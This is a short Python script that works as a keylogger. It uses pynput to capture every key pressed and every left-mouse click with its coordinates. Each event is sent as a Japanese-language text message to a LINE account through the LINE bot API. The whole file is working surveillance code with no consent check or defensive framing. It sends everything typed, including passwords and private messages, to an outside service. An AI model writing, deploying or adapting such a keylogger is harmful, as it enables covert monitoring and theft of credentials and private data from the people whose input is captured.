from pynput import keyboard, mouse

from linebot import LineBotApi
from linebot.models import TextSendMessage

linebot_user_id = ''
linebot_channel_access_token = ''
line_bot_api = LineBotApi(linebot_channel_access_token)

def on_press(key):
    try:
        message = f"キー {key.char} が押されました"
    except AttributeError:
        message = f"特殊キー {key} が押されました"
    line_bot_api.push_message(linebot_user_id, TextSendMessage(text=message))

def on_click(x, y, button, pressed):
    if button == mouse.Button.left and pressed:
        message = f"マウスの左ボタンがクリックされました: ({x}, {y})"
        line_bot_api.push_message(linebot_user_id, TextSendMessage(text=message))

with mouse.Listener(on_click=on_click) as mouse_listener:
    with keyboard.Listener(on_press=on_press) as keyboard_listener:
        mouse_listener.join()
        keyboard_listener.join()